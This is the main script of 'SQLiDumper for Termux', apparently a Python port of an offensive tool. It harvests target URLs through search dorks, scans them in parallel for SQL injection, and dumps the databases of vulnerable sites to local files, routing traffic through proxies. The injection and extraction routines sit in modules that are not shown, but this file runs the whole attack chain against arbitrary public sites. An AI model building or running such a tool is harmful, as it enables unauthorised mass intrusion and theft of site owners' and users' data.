#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
SQLiDumper for Termux
=====================
A Python CLI rewrite of the original SQLiDumper by AngelSecurityTeam,
designed for Termux (Android) and any Linux environment.

Workflow
--------
1.  Harvest URLs from one or many dorks in parallel (live feed to screen).
2.  Present a numbered list — user picks which URLs to scan (or all).
3.  Multi-threaded SQL injection scan (error-based + blind).
4.  For each vulnerable target, ask the user where to save files, then
    run the full DB extraction pipeline (databases → tables → columns → rows).
"""

import argparse
import os
import sys

from utils.config       import Config
from utils.logger       import Logger
from utils.proxy_manager import ProxyManager
from utils.dorker       import Dorker
from utils.selector     import select_urls
from utils.scanner      import Scanner
from utils.dumper       import Dumper
from utils.save_prompt  import ask_save_path

VERSION    = "2.0.0-termux"
CONFIG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "config.json")

# ---------------------------------------------------------------------------
# Banner
# ---------------------------------------------------------------------------

BANNER = (
    "\033[95m\n"
    "  ____   ___  _     _ ____\n"
    " / ___| / _ \\| |   (_)  _ \\  _   _ _ __ ___  _ __   ___ _ __\n"
    " \\___ \\| | | | |   | | | | | | | | | '_ ` _ \\| '_ \\ / _ \\ '__|\n"
    "  ___) | |_| | |___| | |_| | |_| | | | | | | | |_) |  __/ |\n"
    " |____/ \\__\\_\\_____|_|____/ \\__,_|_| |_| |_| .__/ \\___|_|\n"
    "                                             |_|\n"
    f"\033[96m  for Termux  v{VERSION}  \u2014 AngelSecurityTeam port\033[0m\n"
)

# ---------------------------------------------------------------------------
# Argument parser
# ---------------------------------------------------------------------------

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description=f"SQLiDumper v{VERSION} for Termux",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    src = p.add_argument_group("Target / Dork source (at least one required)")
    src.add_argument("-d", "--dork",        metavar="DORK",
                     help="Single dork string.")
    src.add_argument("-l", "--dork-list",   metavar="FILE",
                     help="File with one dork per line.")
    src.add_argument("-t", "--target",      metavar="URL",
                     help="Single URL to scan directly (skip dorking).")
    src.add_argument("-L", "--target-list", metavar="FILE",
                     help="File with one URL per line (skip dorking).")

    opt = p.add_argument_group("Options")
    opt.add_argument("--threads",      metavar="N",    type=int,
                     help="Override thread count from config.")
    opt.add_argument("--no-scan",      action="store_true",
                     help="Harvest URLs only — do not scan.")
    opt.add_argument("--no-dump",      action="store_true",
                     help="Scan only — do not attempt DB extraction.")
    opt.add_argument("--proxy-list",   metavar="FILE",
                     help="File with proxies in  ip:port  format.")
    opt.add_argument("--test-proxies", action="store_true",
                     help="Test proxies and exit.")
    opt.add_argument("--save-dir",     metavar="DIR",
                     help="Skip the save-path prompt and use this directory.")
    return p

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _load_lines(path: str, label: str, logger: Logger) -> list:
    if not os.path.exists(path):
        logger.error(f"{label} file not found: {path}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        return [ln.strip() for ln in fh if ln.strip()]

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    print(BANNER)

    logger = Logger()
    parser = build_parser()
    args   = parser.parse_args()

    # ---- Config ----
    config = Config(CONFIG_FILE)
    if args.threads:
        config.set("threads", args.threads)

    # ---- Proxies ----
    proxy_manager = ProxyManager(config, logger)
    if args.proxy_list:
        if proxy_manager.load_from_file(args.proxy_list):
            proxy_manager.test_proxies()
            if not proxy_manager.working_proxies:
                logger.error("No working proxies found.")
                sys.exit(1)
    if args.test_proxies:
        sys.exit(0)

    # ====================================================================
    # PHASE 1 — URL collection
    # ====================================================================
    targets: list = []

    # --- From dorks ---
    if args.dork or args.dork_list:
        dorks: list = []
        if args.dork:
            dorks.append(args.dork)
        if args.dork_list:
            dorks.extend(_load_lines(args.dork_list, "Dork list", logger))

        dorker = Dorker(config, logger, proxy_manager)
        harvested = dorker.search(dorks)

        logger.success(f"Dorking complete — {len(harvested)} unique URL(s) found.")

        if not harvested:
            logger.error("No URLs harvested. Try different dorks or add proxies.")
            sys.exit(1)

        if args.no_scan:
            out = "harvested_urls.txt"
            with open(out, "w", encoding="utf-8") as fh:
                fh.write("\n".join(harvested) + "\n")
            logger.success(f"Saved {len(harvested)} URLs to {out}")
            sys.exit(0)

        # Interactive selection
        targets = select_urls(harvested, logger)

    # --- Direct targets ---
    if args.target:
        targets.append(args.target)
    if args.target_list:
        targets.extend(_load_lines(args.target_list, "Target list", logger))

    if not targets:
        logger.error("No targets to work with.")
        parser.print_help()
        sys.exit(1)

    # ====================================================================
    # PHASE 2 — Scanning
    # ====================================================================
    logger.info(f"Scanning {len(targets)} target(s) for SQL injection...")
    scanner  = Scanner(config, logger, proxy_manager)
    vulns    = scanner.scan_targets(targets)

    if not vulns:
        logger.error("No vulnerable targets found.")
        sys.exit(0)

    logger.success(f"{len(vulns)} vulnerable target(s) confirmed:")
    for v in vulns:
        logger.vulnerable(f'  {v["url"]}  [{v["type"]}]  param={v["parameter"]}')

    # Save vulnerable list
    vuln_file = "vulnerable.txt"
    with open(vuln_file, "w", encoding="utf-8") as fh:
        for v in vulns:
            fh.write(f'{v["url"]} ({v["type"]}) param={v["parameter"]}\n')
    logger.info(f"Vulnerable list saved to {vuln_file}")

    if args.no_dump:
        sys.exit(0)

    # ====================================================================
    # PHASE 3 — DB Extraction
    # ====================================================================
    dumper = Dumper(config, logger, proxy_manager)

    for idx, vuln in enumerate(vulns, start=1):
        print()
        logger.info(
            f"[{idx}/{len(vulns)}] Starting extraction for: {vuln['url']}"
        )

        # Ask user where to save (or use --save-dir override)
        if args.save_dir:
            # Create a sub-folder per target to avoid collisions
            from urllib.parse import urlparse
            host = urlparse(vuln["url"]).netloc.replace(":", "_")
            save_dir = os.path.join(args.save_dir, host)
        else:
            save_dir = ask_save_path(logger)

        success = dumper.dump(vuln, save_dir)
        if success:
            logger.success(f"Extraction complete. Files saved to: {save_dir}")
        else:
            logger.error(f"Extraction failed for: {vuln['url']}")


if __name__ == "__main__":
    main()
